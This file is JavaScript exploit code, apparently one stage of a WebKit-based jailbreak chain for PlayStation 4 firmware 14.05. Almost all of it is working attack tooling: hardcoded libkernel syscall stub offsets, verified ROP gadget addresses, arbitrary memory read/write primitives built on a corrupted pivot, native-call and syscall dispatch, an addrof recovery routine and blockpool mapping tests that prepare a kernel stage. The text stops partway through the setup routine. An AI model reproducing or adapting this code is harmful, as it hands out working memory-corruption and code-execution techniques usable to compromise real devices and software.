/*
 * 14.05 L1B/HEN persistent environment adapter for the CVE-UREF2 chain.
 *
 * Loaded after the main chain script. If the chain reached the guarded
 * cellpivot and exposed window.__urefPivot, and the page carries envtest=1,
 * this bootstraps the environment needed by the
 * 14.04 hunt8l1brev/H4 code on 14.05:
 *
 *   - derives libkernel_web base from the verified mprotect GOT leak
 *     (pivot.read0, which points at libkernel_web + 0x2b8e0),
 *   - boot(): legacy S7-nativeCall path (arena via sys477, smoke, hinttest).
 *     On 14.05 the S7 FontCascade follow trigger hung at its fifth native call
 *     (rid mxtghali-f8wt9vsh6b, round 104/__error), so this path is retained
 *     for reference but is no longer selected by the current root button.
 *   - bootSetup() (persistsetup=1): no native calls; validates addrof via a
 *     marker Uint8Array expando property, the Math.expm1 NativeExecutable and
 *     all 15 14.05 pivot gadget signatures, and recovers a normal JS
 *     ArrayBuffer backing-store address for the persistent pivot,
 *   - installPersistent() (persistcall=1, after bootSetup): redirects
 *     Math.expm1's NativeExecutable m_function to G0, builds the native pivot
 *     store/pivot/stack/frame contexts in the leaked arena, self-tests
 *     RAX=c.P, then exposes the persistent sc/callAddr/alloc/errnoNow
 *     environment and smoke-tests __error, mmap, munmap, and close,
 *   - the legacy boot allocates a 4 MiB sys477 arena and exposes p, alloc,
 *     Int64, syscall dispatch, callAddr, errnoNow, and runs a userland smoke
 *     test; bootSetup patches nothing and makes no native call.
 *
 * No sys654 commit, sys595 patch, kernel R/W, or HEN launch is performed here.
 * Serves /meridian/meridian1405.js.
 */
(function () {
  "use strict";

  var W = (typeof window !== "undefined") ? window : null;
  if (!W) return;

  var PARAMS = null;
  try {
    PARAMS = new URLSearchParams((W.location && W.location.search) || "");
  } catch (_) { PARAMS = null; }

  var STUBS = {
    92: 0x2b640,   // fcntl                (pipedw1405)
    431: 0x2bc30,  // thr_exit             (pipedw1405)
    455: 0x2ba30,  // thr_new              (pipedw1405)
    487: 0x2ba70,  // cpuset_getaffinity   (pipedw1405)
    488: 0x2bd00,  // cpuset_setaffinity   (pipedw1405)
    3: 0x2c160,    // read
    4: 0x2b8c0,    // write
    6: 0x2d610,    // close
    20: 0x2cb60,   // getpid
    24: 0x2d5d0,   // getuid
    25: 0x2b4c0,   // geteuid
    253: 0x2d350,  // syscall 253 (kernel handler extracts proc+0xa8 bit; libkernel
                   // table mislabels it is_in_sandbox)
    585: 0x2bc50,  // syscall 585 = is_in_sandbox: returns fd_rdir != rootvnode
                   // (libkernel table mislabels the stub ipmimgr_call)
    29: 0x2c330,   // recvfrom
    42: 0x2ba00,   // pipe
    362: 0x2d0e0,  // kqueue
    363: 0x2c310,  // kevent
    54: 0x2cfe0,   // ioctl
    73: 0x2b140,   // munmap
    74: 0x2b8e0,   // mprotect (leak target)
    75: 0x2be60,   // madvise
    97: 0x2d040,   // socket
    202: 0x2bf40,  // __sysctl
    240: 0x2d4b0,  // nanosleep
    477: 0x2d120,  // mmap
    586: 0x2c060,  // dmem_container
    595: 0x2bce0,  // sys_dynlib_unload_prx stub
    653: 0x2c810,  // blockpool open
    654: 0x2b360,  // blockpool commit
    655: 0x2c0c0,  // blockpool decommit
    671: 0x2ce70,  // page-table stats
    673: 0x2c020,  // blockpool move
  };

  var MPROTECT_RVA = 0x2b8e0;
  var MMAP_RVA = 0x2d120;
  var HEN_ERROR_OFF = 0x25e70;
  var HEN_PTHREAD_OFF = 0x214d0;
  var ARENA_SIZE_DEFAULT = 0x400000;
  var WK_EXPM1_RVA = 0x25b3490;

  /*
   * 14.05 libSceNKWebKit signatures.  Each entry is [RVA, expected bytes].
   * The native pointer of Math.expm1's NativeExecutable is used to derive the
   * WebKit base, then every gadget is verified before it is ever used.
   * The pop r8/r9 bytes carry REX.R in addition to REX.B on this build, but
   * remain pop r8;ret / pop r9;ret.
   */
  var WK_GADGETS = {
    POP_RDI: [0x2214d60, [0x5f, 0xc3]],
    POP_RSI: [0xbe855, [0x5e, 0xc3]],
    POP_RDX: [0x84b6ca, [0x5a, 0xc3]],
    POP_RCX: [0x128bafe, [0x59, 0xc3]],
    POP_R8: [0x19276a1, [0x47, 0x58, 0xc3]],
    POP_R9: [0x19f15a1, [0x47, 0x59, 0xc3]],
    POP_RAX: [0x2ec83, [0x58, 0xc3]],
    LEAVE_RET: [0x7ff7d7, [0xc9, 0xc3]],
    MOV_QWORD_PTR_RDI_RAX_RET: [0x1f85b, [0x48, 0x89, 0x07, 0xc3]],
    G0: [0x298a348,
      [0x48, 0x8b, 0x7e, 0x30, 0x48, 0x8b, 0x07, 0xff, 0x10]],
    G1: [0x10e7c3, [0x58, 0x48, 0x8b, 0x07, 0xff, 0x60, 0x18]],
    G2: [0x95fed0,
      [0x55, 0x48, 0x89, 0xe5, 0x48, 0x8b, 0x07, 0xff, 0x50, 0x10]],
    G3: [0xdfec96,
      [0x48, 0x8b, 0x78, 0x08, 0x48, 0x8b, 0x07, 0xff, 0x50, 0x20]],
    G4: [0x86e03a,
      [0x48, 0x8b, 0x50, 0x38, 0x48, 0x8b, 0x07, 0xff, 0x50, 0x10]],
    G5: [0x2ae81ca, [0x52, 0x5c, 0xc3]],
  };

  var RUN_ID = "env-" + Date.now().toString(36);

  function zeroFill(number, width) {
    var s = number.toString();
    while (s.length < width) s = "0" + s;
    return s;
  }

  /* The 14.04 int64 contract exposes .low/.low32-style properties, add32 and
      sub32; hunt8l1brev uses .lo/.hi on its own A() objects and on sc results,
      so both spellings are supported. */
  function U64(low, hi) {
    this.low = low >>> 0;
    this.hi = hi >>> 0;
    this.backing = null;
  }
  Object.defineProperty(U64.prototype, "lo", {
    get: function () { return this.low >>> 0; },
    set: function (v) { this.low = v >>> 0; },
  });
  U64.prototype.add32 = function (val) {
    var sv = val | 0;
    var old = this.low >>> 0;
    var nlo = (old + sv) >>> 0;
    var nhi = this.hi >>> 0;
    if (sv >= 0) { if (nlo < old) nhi = (nhi + 1) >>> 0; }
    else { if (nlo > old) nhi = (nhi - 1) >>> 0; }
    return new U64(nlo, nhi);
  };
  U64.prototype.add32inplace = function (val) {
    var q = this.add32(val);
    this.low = q.low;
    this.hi = q.hi;
    return this;
  };
  U64.prototype.sub32 = function (val) {
    var sub = val >>> 0;
    var old = this.low >>> 0;
    var nlo = (old - sub) >>> 0;
    var nhi = this.hi >>> 0;
    if (old < sub) nhi = (nhi - 1) >>> 0;
    return new U64(nlo, nhi);
  };
  U64.prototype.sub32inplace = function (val) {
    var q = this.sub32(val);
    this.low = q.low;
    this.hi = q.hi;
    return this;
  };
  U64.prototype.and32 = function (val) {
    return new U64(this.low & (val >>> 0), this.hi);
  };
  U64.prototype.and64 = function (vallo, valhi) {
    return new U64(this.low & (vallo >>> 0), this.hi & (valhi >>> 0));
  };
  U64.prototype.toString = function (radix) {
    radix = radix || 10;
    var lo_str = (this.low >>> 0).toString(radix);
    var hi_str = (this.hi >>> 0).toString(radix);
    if (this.hi === 0) return lo_str;
    var width = (radix === 16) ? 8 : Math.ceil(32 / Math.log2(radix));
    return hi_str + zeroFill(lo_str, width);
  };
  U64.prototype.toNumber = function () {
    return (this.hi >>> 0) * 4294967296 + (this.low >>> 0);
  };

  function numToU64(n) {
    if (typeof n === "bigint") {
      var b = BigInt.asUintN(64, n);
      return new U64(Number(b & 0xffffffffn), Number((b >> 32n) & 0xffffffffn));
    }
    if (n && typeof n === "object" &&
        (n.lo !== undefined || n.low !== undefined) && n.hi !== undefined) {
      return new U64(n.lo !== undefined ? n.lo : n.low, n.hi);
    }
    n = Number(n);
    if (!isFinite(n)) n = 0;
    var lo = n % 4294967296;
    if (lo < 0) lo += 4294967296;
    return new U64(lo, Math.floor(n / 4294967296));
  }

  function addrNum(a) {
    var q = numToU64(a);
    return (q.hi >>> 0) * 4294967296 + (q.low >>> 0);
  }

  function writePair(view, off, low, hi) {
    for (var i = 0; i < 4; i++) view[off + i] = (low >>> (8 * i)) & 0xff;
    for (var j = 0; j < 4; j++) view[off + 4 + j] = (hi >>> (8 * j)) & 0xff;
  }

  function writeU64Num(view, off, n) {
    var q = numToU64(n);
    writePair(view, off, q.low, q.hi);
  }

  function sameAddr(a, b) {
    var x = numToU64(a), y = numToU64(b);
    return x.low === y.low && x.hi === y.hi;
  }

  function hexU64(q) {
    var x = numToU64(q);
    return "0x" + x.toString(16);
  }

  function plausiblePtr(q) {
    var x = numToU64(q);
    return (x.low !== 0 || x.hi !== 0) &&
      x.hi <= 0xffff && (x.low & 7) === 0;
  }

  function emit(tag, detail) {
    var s = tag + (detail ? " " + detail : "");
    try {
      var out = W.document && W.document.getElementById
        ? W.document.getElementById("out") : null;
      if (out) out.textContent += "\n" + s;
    } catch (_) {}
    try {
      if (W.navigator && W.navigator.sendBeacon)
        W.navigator.sendBeacon("/result", "CVE-UREF2 " + s + " rid=" + RUN_ID + "\n");
    } catch (_) {}
    try {
      if (W.MeridianLoader && W.MeridianLoader.notify)
        W.MeridianLoader.notify(tag, detail || "");
    } catch (_) {}
  }

  function oobProgressStart(msg) {
    try { W.__urefOobBusy = true; } catch (_) {}
    /* The MERIDIAN loader owns all visible progress/status on the root page.
       Never inject the old technical banner over it. */
    if (W.MeridianLoader) {
      try { if (W.MeridianLoader.setMessage) W.MeridianLoader.setMessage("Loading."); } catch (_) {}
      return;
    }
    try {
      var d = W.document;
      if (!d || !d.body) return;
      var el = d.getElementById ? d.getElementById("__urefOobProgress") : null;
      if (!el) {
        el = d.createElement("div");
        el.id = "__urefOobProgress";
        el.style.cssText =
          "position:fixed;left:0;right:0;top:0;z-index:2147483647;" +
          "background:#3a1c00;color:#ffe3b0;border-bottom:3px solid #ffb14d;" +
          "padding:10px 14px;font:700 15px/1.4 system-ui,sans-serif;" +
          "text-align:center;pointer-events:none";
        d.body.appendChild(el);
      }
      el.style.display = "block";
      el.textContent = String(msg) +
        " - DO NOT reload, go back, or start another run; wait for completion.";
    } catch (_) {}
  }

  function oobProgressStop() {
    try { W.__urefOobBusy = false; } catch (_) {}
    try {
      var d = W.document;
      var el = d && d.getElementById ? d.getElementById("__urefOobProgress") : null;
      if (el) el.style.display = "none";
    } catch (_) {}
    try { W.__urefOobPending = false; } catch (_) {}
  }

  function makeP(pivot) {
    var exactAddr = null;
    var exactView = null;
    var large = false;
    var pageCache = [];
    /* Before the ArrayBuffer is enlarged, views are only 32 bytes and must
       start exactly at the target. After enlargement, keep a few page-based
       views; this cuts the H4 502 KiB copy and libkernel veneer scan from
       hundreds of thousands of view allocations to a few hundred. */
    function loc(a) {
      var n = addrNum(a);
      if (!large) {
        if (exactAddr !== n) {
          exactAddr = n;
          exactView = pivot.retarget(n);
        }
        return { v: exactView, o: 0 };
      }
      var base = n - (n % 4096);
      for (var i = 0; i < pageCache.length; i++)
        if (pageCache[i].base === base)
          return { v: pageCache[i].v, o: n - base };
      var v = pivot.retarget(base);
      pageCache.unshift({ base: base, v: v });
      if (pageCache.length > 4) pageCache.pop();
      return { v: v, o: n - base };
    }
    var p = {
      read1: function (a) {
        var L = loc(a);
        return L.v[L.o] & 0xff;
      },
      read2: function (a) {
        var L = loc(a), v = L.v, o = L.o;
        return (v[o] | (v[o + 1] << 8)) >>> 0;
      },
      read4: function (a) {
        var L = loc(a), v = L.v, o = L.o;
        return (v[o] | (v[o + 1] << 8) | (v[o + 2] << 16) |
          (v[o + 3] << 24)) >>> 0;
      },
      read8: function (a) {
        var L = loc(a), v = L.v, o = L.o;
        var lo = (v[o] | (v[o + 1] << 8) | (v[o + 2] << 16) |
          (v[o + 3] << 24)) >>> 0;
        var hi = (v[o + 4] | (v[o + 5] << 8) | (v[o + 6] << 16) |
          (v[o + 7] << 24)) >>> 0;
        return new U64(lo, hi);
      },
      write1: function (a, val) {
        var L = loc(a);
        L.v[L.o] = Number(val) & 0xff;
      },
      write2: function (a, val) {
        var L = loc(a), v = L.v, o = L.o, n = Number(val) >>> 0;
        v[o] = n & 0xff; v[o + 1] = (n >>> 8) & 0xff;
      },
      write4: function (a, val) {
        var L = loc(a), v = L.v, o = L.o, q = numToU64(val);
        for (var i = 0; i < 4; i++)
          v[o + i] = (q.low >>> (8 * i)) & 0xff;
      },
      write8: function (a, val) {
        var L = loc(a), v = L.v, o = L.o, q = numToU64(val);
        writePair(v, o, q.low, q.hi);
      },
      setLarge: function (flag) {
        large = !!flag;
        exactAddr = null;
        exactView = null;
        pageCache = [];
      },
    };
    return p;
  }

  function boot(pivot) {
    RUN_ID = (pivot && pivot.runId) ? String(pivot.runId) : RUN_ID;
    function fail(where, msg) {
      emit("HEN1405-ENV", "ABORT " + where + " " + msg);
      try { W.document.title = "PS4 HEN-ENV FAIL"; } catch (_) {}
      return null;
    }
    if (!pivot) return fail("pivot", "missing");
    if (!pivot.retarget || !pivot.nativeCall)
      return fail("api", "cellpivotNativeApi missing");
    if (!(pivot.read0 > 0) || !isFinite(pivot.read0))
      return fail("leak", "read0 invalid");

    var libNum = Number(pivot.read0) - MPROTECT_RVA;
    if (!(libNum > 0) || !isFinite(libNum))
      return fail("base", "invalid libkernel_web base");
    var libBase = numToU64(libNum);
    var p = makeP(pivot);

    function stubMatches(rva, num) {
      var q = p.read8(libNum + rva);
      var got = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
      return (q.low & 0x00ffffff) === 0xc0c748 &&
        (q.hi >>> 24) === 0x49 && got === num;
    }
    if (!stubMatches(MPROTECT_RVA, 74) || !stubMatches(MMAP_RVA, 477))
      return fail("base", "stub pattern mismatch at lib=0x" + libNum.toString(16) +
        " read0=0x" + Number(pivot.read0).toString(16));
    var pthrByte = p.read1(libNum + HEN_PTHREAD_OFF) & 0xff;
    var errorByte = p.read1(libNum + HEN_ERROR_OFF) & 0xff;
    if ((pthrByte !== 0x55 && pthrByte !== 0xf3) || errorByte !== 0x55)
      return fail("base", "libkernel prologue mismatch pthread=0x" +
        pthrByte.toString(16) + " error=0x" + errorByte.toString(16));

    emit("HEN1405-ENV", "BASE libkernel_web=0x" + libNum.toString(16) +
      " read0=0x" + Number(pivot.read0).toString(16) + " stubs=ok");

    var arenaSize = parseInt((PARAMS && PARAMS.get("envArenaSize")) || "", 16);
    if (!(arenaSize >= 0x10000 && arenaSize <= 0x1000000) ||
        (arenaSize & 0xfff) !== 0)
      arenaSize = ARENA_SIZE_DEFAULT;

    var bootMmap = pivot.nativeCall(libNum + MMAP_RVA,
      [0, arenaSize, 3, 0x1002, -1, 0], []);
    if (!bootMmap || !bootMmap.ok)
      return fail("mmap", "nativeCall " + (bootMmap && bootMmap.err
        ? bootMmap.err : "failed"));
    var alo = (bootMmap.qword0Lo !== undefined ? bootMmap.qword0Lo
      : bootMmap.qword0) >>> 0;
    var ahi = (bootMmap.qword0Hi !== undefined ? bootMmap.qword0Hi : 0) >>> 0;
    if (alo === 0xffffffff && ahi === 0xffffffff)
      return fail("mmap", "returned -1");
    var arenaNum = ahi * 4294967296 + alo;
    emit("HEN1405-ENV", "ARENA mmap=0x" + arenaNum.toString(16) +
      " size=0x" + arenaSize.toString(16));

    var sizeView = pivot.retarget(pivot.hitAddr + 0x20);
    if (!sizeView || sizeView.length < 17)
      return fail("arena", "size view too short");
    writeU64Num(sizeView, 0, arenaSize);
    writeU64Num(sizeView, 8, arenaSize);
    sizeView[16] = 0;

    var arenaView;
    try { arenaView = pivot.retarget(arenaNum); }
    catch (e) { return fail("arena", "retarget " + e); }
    if (!arenaView || arenaView.length !== arenaSize)
      return fail("arena", "view length " + (arenaView ? arenaView.length : -1) +
        " want " + arenaSize);
    emit("HEN1405-ENV", "ARENA view-length=0x" + arenaView.length.toString(16));
    p.setLarge(true);

    var arenaUsed = 0;
    function alloc(size) {
      size = Number(size);
      if (!(size > 0)) size = 1;
      size = Math.ceil(size);
      var off = (arenaUsed + 15) & ~15;
      if (off + size > arenaSize)
        throw new Error("HEN1405 arena OOM: need " + size + " at 0x" +
          off.toString(16));
      arenaUsed = off + size;
      var atNum = arenaNum + off;
      var full = pivot.retarget(atNum);
      var u8 = full.subarray(0, size);
      var dv = new DataView(full.buffer, full.byteOffset, size);
      var at = numToU64(atNum);
      return { ab: full.buffer, u8: u8, dv: dv, at: at, addr: at };
    }

    function callAddr(target, argArray) {
      var t = addrNum(target);
      if (!(t > 0) || !isFinite(t))
        throw new Error("HEN1405 invalid callAddr target");
      var args;
      if (argArray === undefined) args = [];
      else if (Array.isArray(argArray)) args = argArray;
      else args = Array.prototype.slice.call(arguments, 1);
      var r = pivot.nativeCall(t, args, []);
      if (!r || !r.ok)
        throw new Error("HEN1405 nativeCall failed: " +
          (r && r.err ? r.err : "unknown"));
      var lo = (r.qword0Lo !== undefined ? r.qword0Lo
        : (r.qword0 >>> 0)) >>> 0;
      var hi = (r.qword0Hi !== undefined ? r.qword0Hi
        : Math.floor((r.qword0 || 0) / 4294967296)) >>> 0;
      var out = new U64(lo, hi);
      out.i32 = lo | 0;
      out.qword0 = r.qword0;
      return out;
    }

    function sc(num) {
      var rva = STUBS[num];
      if (rva === undefined)
        throw new Error("HEN1405 no libkernel stub for syscall " + num);
      var args = (arguments.length === 2 && Array.isArray(arguments[1]))
        ? arguments[1] : Array.prototype.slice.call(arguments, 1);
      return callAddr(libBase.add32(rva), args);
    }

    function stubFor(num) {
      var rva = STUBS[num];
      return (rva === undefined) ? null : libBase.add32(rva);
    }

    function seedStubs(list) {
      var l = list && list.length ? list : Object.keys(STUBS);
      return l.filter(function (n) { return STUBS[n] === undefined; });
    }

    var errnoPtr = null;
    function errnoNow() {
      try {
        if (!errnoPtr) {
          var r = callAddr(libBase.add32(HEN_ERROR_OFF), []);
          if (r.lo === 0 && r.hi === 0) return -1;
          errnoPtr = new U64(r.lo, r.hi);
        }
        return p.read4(errnoPtr) | 0;
      } catch (_) { return -1; }
    }

    function globalCallAddr(target) {
      return callAddr(target, Array.prototype.slice.call(arguments, 1));
    }

    /* Userland-only test for the open L1B question: with a known-free 2 MiB
       hole at a page-aligned but non-2MiB-aligned hint B, does a non-MAP_FIXED
       2 MiB blockpool mmap land exactly at B?  A 4 MiB anon guard is mapped
       first, then the hole is made with munmap.  No sys654 commit and no
       PTE-writer trigger. */
    function hinttest() {
      var MB2 = 0x200000;
      var BP_PROT = 0x33, BP_EXPAND = 0xC020A801;
      var PROT_NONE = 0, MAP_SHARED = 1, MAP_PRIVATE = 2, MAP_ANON = 0x1000;
      function hlog(s) { emit("HEN1405-HINT", s); }
      function errnoOf(r) { return (r.i32 < 0) ? (errnoNow() || 9999) : 0; }
      function failed(r) {
        return (r.low >>> 0) === 0xffffffff && (r.hi >>> 0) === 0xffffffff;
      }
      hlog("BEGIN envtest=1 hinttest=1");

      var ro = sc(653, [0]);
      var roe = errnoOf(ro);
      if (roe) {
        hlog("ABORT bp_open errno=" + roe);
        return { ok: false, reason: "bp-open" };
      }
      var fd = ro.i32 >>> 0;
      hlog("BP_OPEN fd=0x" + fd.toString(16));

      var ex = alloc(32);
      function expand(name, startHi, endHi) {
        ex.u8.fill(0);
        ex.dv.setUint32(0, 0x400000, true);
        ex.dv.setUint32(8, 0, true);
        ex.dv.setUint32(12, startHi, true);
        ex.dv.setUint32(16, 0, true);
        ex.dv.setUint32(20, endHi, true);
        var e = errnoOf(sc(54, [fd, BP_EXPAND, ex.at]));
        hlog("BP_EXPAND " + name + " errno=" + e);
        return !e;
      }
      if (!expand("high", 0x20, 0x24) && !expand("low", 0, 4)) {
        hlog("ABORT BP_EXPAND");
        return { ok: false, reason: "expand" };
      }

      var g = sc(477, [0, 4 * MB2, PROT_NONE, MAP_ANON | MAP_PRIVATE, -1, 0]);
      if (failed(g)) {
        hlog("ABORT guard mmap errno=" + (errnoNow() || 9999));
        return { ok: false, reason: "guard" };
      }
      var gNum = addrNum(g);
      var bNum = gNum + 0x1F4000;
      if ((bNum % MB2) === 0) bNum += 0x1000;
      if (bNum + MB2 > gNum + 4 * MB2) {
        hlog("ABORT hole outside guard G=" + hexU64(g) +
          " B=0x" + bNum.toString(16));
        return { ok: false, reason: "hole-range" };
      }
      var B = numToU64(bNum);
      hlog("GUARD G=" + hexU64(g) + " size=0x800000 B=" + hexU64(B));

      var un = sc(73, [B, MB2]);
      var une = errnoOf(un);
      if (une) {
        hlog("ABORT hole munmap errno=" + une);
        return { ok: false, reason: "hole-munmap" };
      }
      hlog("HOLE unmap=ok B=" + hexU64(B));

      var mb = sc(477, [B, MB2, BP_PROT, MAP_SHARED, fd, 0]);
      if (failed(mb)) {
        hlog("RESULT blockpool mmap failed errno=" + (errnoNow() || 9999) +
          " B=" + hexU64(B));
        return { ok: false, reason: "bp-mmap", B: hexU64(B) };
      }
      var atHint = sameAddr(mb, B);
      var next = Math.ceil(bNum / MB2) * MB2;
      hlog("RESULT B=" + hexU64(B) + " next2M=0x" + next.toString(16) +
        " ret=" + hexU64(mb) + " atHint=" + (atHint ? 1 : 0));
      return { ok: true, atHint: atHint, guard: hexU64(g),
        B: hexU64(B), ret: hexU64(mb) };
    }

    var off = {
      k__error: HEN_ERROR_OFF,
      k_pthread_create: HEN_PTHREAD_OFF,
      wk_POP_RDI_RET: WK_GADGETS.POP_RDI[0],
      wk_POP_RSI_RET: WK_GADGETS.POP_RSI[0],
      wk_POP_RDX_RET: WK_GADGETS.POP_RDX[0],
      wk_MOV_QWORD_PTR_RDI_RAX_RET: WK_GADGETS.MOV_QWORD_PTR_RDI_RAX_RET[0],
    };
    var env = {
      ready: false,
      U64: U64,
      int64: U64,
      int: U64,
      p: p,
      alloc: alloc,
      sc: sc,
      stubFor: stubFor,
      seedStubs: seedStubs,
      callAddr: callAddr,
      errnoNow: errnoNow,
      hinttest: hinttest,
      P: PARAMS,
      params: PARAMS,
      report: function (s) { emit("HEN1405", String(s)); },
      cursor: function (s) { emit("HEN1405-CUR", String(s)); },
      ctx: {
        libkernelBase: libBase,
        off: off,
        p: p,
        int64: U64,
        int: U64,
        callAddr: callAddr,
        params: PARAMS,
      },
      libkernelBase: libBase,
      off: off,
      arenaBase: numToU64(arenaNum),
      arenaSize: arenaSize,
      arenaView: arenaView,
      arenaUsed: function () { return arenaUsed; },
      smoke: null,
    };

    W.p = p;
    W.int64 = U64;
    W.alloc = alloc;
    W.callAddr = globalCallAddr;
    W.libkernelBase = libBase;
    W.off = off;

    var smoke = {};
    try {
      p.write8(arenaNum + 0x800, new U64(0x55667788, 0x11223344));
      var q = p.read8(arenaNum + 0x800);
      smoke.p = (q.low === 0x55667788 && q.hi === 0x11223344);
      p.write1(arenaNum + 0x804, 0x5a);
      smoke.p1 = (p.read1(arenaNum + 0x804) === 0x5a);

      var b = alloc(64);
      b.dv.setUint32(0, 0xdeadbeef, true);
      b.u8[4] = 0x5a;
      smoke.alloc = ((p.read4(b.at) >>> 0) === 0xdeadbeef &&
        p.read1(b.at.add32(4)) === 0x5a);

      /* Exercise U64-object and BigInt arguments through sc()/nativeCall. */
      var mm = sc(477, [new U64(0, 0), 0x1000, 3, 0x1002, -1n, new U64(0, 0)]);
      var mmFail = (mm.lo === 0xffffffff && mm.hi === 0xffffffff);
      smoke.scMmap = !mmFail;
      if (!mmFail) {
        var un = sc(73, [mm, 0x1000]);
        smoke.scMunmap = (un.lo === 0 && un.hi === 0);
      } else {
        smoke.scMunmap = false;
      }

      /* Invalid close: tests sc return -1 and the __error-dependent errnoNow. */
      var cr = sc(6, [0x7fffffff]);
      smoke.close = (cr.lo === 0xffffffff && cr.hi === 0xffffffff);
      smoke.errno = errnoNow();
      smoke.errnoOk = (smoke.close && smoke.errno === 9);
    } catch (e) {
      emit("HEN1405-ENV", "SMOKE-ERROR " +
        String(e && e.stack ? e.stack : e));
    }

    var all = !!(smoke.p && smoke.p1 && smoke.alloc && smoke.scMmap &&
      smoke.scMunmap && smoke.errnoOk);
    smoke.all = all;
    env.smoke = smoke;
    env.ready = all;
    W.__urefEnv = env;
    W.__urefEnvReady = all;
    emit("HEN1405-ENV", "SMOKE p=" + (smoke.p ? 1 : 0) +
      " p1=" + (smoke.p1 ? 1 : 0) +
      " alloc=" + (smoke.alloc ? 1 : 0) +
      " scMmap=" + (smoke.scMmap ? 1 : 0) +
      " scMunmap=" + (smoke.scMunmap ? 1 : 0) +
      " close=" + (smoke.close ? 1 : 0) +
      " errno=" + (smoke.errno === undefined ? "none" : smoke.errno) +
      " => " + (all ? "READY" : "FAIL"));
    try { W.document.title = all ? "PS4 HEN-ENV READY" : "PS4 HEN-ENV FAIL"; }
    catch (_) {}
    if (PARAMS && PARAMS.get("hinttest") === "1") {
      if (!all) {
        emit("HEN1405-HINT", "SKIP env-not-ready");
      } else {
        try {
          env.hint = hinttest();
          W.__urefHint = env.hint;
          try {
            W.document.title = env.hint && env.hint.ok
              ? ("PS4 HEN-HINT atHint=" + (env.hint.atHint ? 1 : 0))
              : "PS4 HEN-HINT FAIL";
          } catch (_) {}
        } catch (e) {
          emit("HEN1405-HINT", "ERROR " +
            String(e && e.stack ? e.stack : e));
          try { W.document.title = "PS4 HEN-HINT ERROR"; } catch (_) {}
        }
      }
    }
    return env;
  }

  /*
   * Setup-only stage: prove that the chain's marker view provides a usable
   * addrof, that Math.expm1 gives us the 14.05 WebKit base while all pivot
   * gadgets match, and that a normal JS ArrayBuffer's backing store can be
   * recovered through the marker ArrayBuffer's contents.  This performs no
   * native calls and patches nothing; it exists so the layout assumptions can
   * be checked from server logs before any control-flow hijack is attempted.
   */
  function bootSetup(pivot) {
    RUN_ID = (pivot && pivot.runId) ? String(pivot.runId) : RUN_ID;
    function slog(tag, detail) {
      emit("HEN1405-PIVOT", tag + (detail ? " " + detail : ""));
    }
    function fail(where, msg) {
      emit("HEN1405-PIVOT", "ABORT " + where + " " + msg);
      try { W.document.title = "PS4 HEN-PIVOT FAIL"; } catch (_) {}
      if (where === "view" && pivot && pivot.retryAuto &&
          (pivot.retryMax | 0) > 0 &&
          ((pivot.retry | 0) + 1) < (pivot.retryMax | 0)) {
        try {
          var nextRetry = (pivot.retry | 0) + 1;
          var u = new URL(location.href);
          u.searchParams.set("retry", String(nextRetry));
          emit("HEN1405-PIVOT", "SETUP-AUTO-RETRY retry=" + nextRetry +
            " max=" + (pivot.retryMax | 0) + " reason=" + where);
          setTimeout(function () {
            try { sessionStorage.setItem("cveUrefArm", "1"); } catch (_) {}
            try { location.replace(u.toString()); }
            catch (_) { location.href = u.toString(); }
          }, 2000);
        } catch (_) {}
      }
      return null;
    }
    if (!pivot) return fail("pivot", "missing");
    if (!pivot.retarget) return fail("api", "retarget missing");
    if (!(pivot.read0 > 0) || !isFinite(pivot.read0))
      return fail("leak", "read0 invalid");

    var libNum = Number(pivot.read0) - MPROTECT_RVA;
    if (!(libNum > 0) || !isFinite(libNum))
      return fail("base", "invalid libkernel_web base");
    var libBase = numToU64(libNum);
    var p = makeP(pivot);

    function stubMatches(rva, num) {
      var q = p.read8(libNum + rva);
      var got = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
      return (q.low & 0x00ffffff) === 0xc0c748 &&
        (q.hi >>> 24) === 0x49 && got === num;
    }
    if (!stubMatches(MPROTECT_RVA, 74) || !stubMatches(MMAP_RVA, 477))
      return fail("base", "stub pattern mismatch at lib=0x" + libNum.toString(16) +
        " read0=0x" + Number(pivot.read0).toString(16));
    var pthrByte = p.read1(libNum + HEN_PTHREAD_OFF) & 0xff;
    var errorByte = p.read1(libNum + HEN_ERROR_OFF) & 0xff;
    if ((pthrByte !== 0x55 && pthrByte !== 0xf3) || errorByte !== 0x55)
      return fail("base", "libkernel prologue mismatch pthread=0x" +
        pthrByte.toString(16) + " error=0x" + errorByte.toString(16));
    slog("BASE", "libkernel_web=0x" + libNum.toString(16) +
      " read0=0x" + Number(pivot.read0).toString(16) + " stubs=ok");

    var PROP = "__hen1405_leak__";
    var vrs = (pivot.viewRefs && pivot.viewRefs.length) ? pivot.viewRefs : [];
    var abRefs = (pivot.abRefs && pivot.abRefs.length) ? pivot.abRefs : [];
    var vr = null;
    for (var vi = 0; vi < vrs.length; vi++) {
      var cand = vrs[vi];
      if (!cand || !cand.view || !(cand.cell > 0) ||
          !(cand.marker > 0) || !(cand.len > 0))
        continue;
      try {
        var candCell = numToU64(cand.cell);
        var vec = p.read8(candCell.add32(0x10));
        var lenQ = p.read8(candCell.add32(0x18));
        if (addrNum(vec) !== Number(cand.marker)) continue;
        if ((lenQ.low >>> 0) !== (Number(cand.len) >>> 0)) continue;
        vr = cand;
        break;
      } catch (_) {}
    }
    /* If no marker view cell was found, use the selected marker's
       JSArrayBuffer wrapper. The chain supplies candidate wrapper cells found
       by scanning for the known ArrayBuffer m_impl pointer. Adding an expando
       property changes the true wrapper's JSCell header (and usually its
       butterfly); that change identifies the wrapper without another leak. */
    if (!vr && abRefs.length) {
      var abRef = null;
      var abSeen = {};
      var abCandidates = [];
      for (var ai = 0; ai < abRefs.length; ai++) {
        var ac = abRefs[ai];
        if (!ac || !ac.ab || !(ac.cell > 0) || (ac.cell % 8) !== 0)
          continue;
        if (!abRef) abRef = ac.ab;
        else if (ac.ab !== abRef) continue;
        var acKey = String(ac.cell);
        if (abSeen[acKey]) continue;
        abSeen[acKey] = 1;
        try {
          var acCell = numToU64(ac.cell);
          if (ac.impl && !sameAddr(p.read8(acCell.add32(0x10)), ac.impl))
            continue;
          var acHdr = p.read8(acCell);
          var acBfly = p.read8(acCell.add32(0x08));
          abCandidates.push({ entry: ac, cell: acCell, hdr: acHdr, bfly: acBfly });
        } catch (_) {}
      }
      if (abRef && abCandidates.length) {
        var abAssigned = false;
        try { abRef[PROP] = abRef; abAssigned = true; } catch (_) {}
        if (abAssigned) {
          var abChanged = [];
          for (var ci = 0; ci < abCandidates.length; ci++) {
            var cc = abCandidates[ci];
            var hdr2 = p.read8(cc.cell);
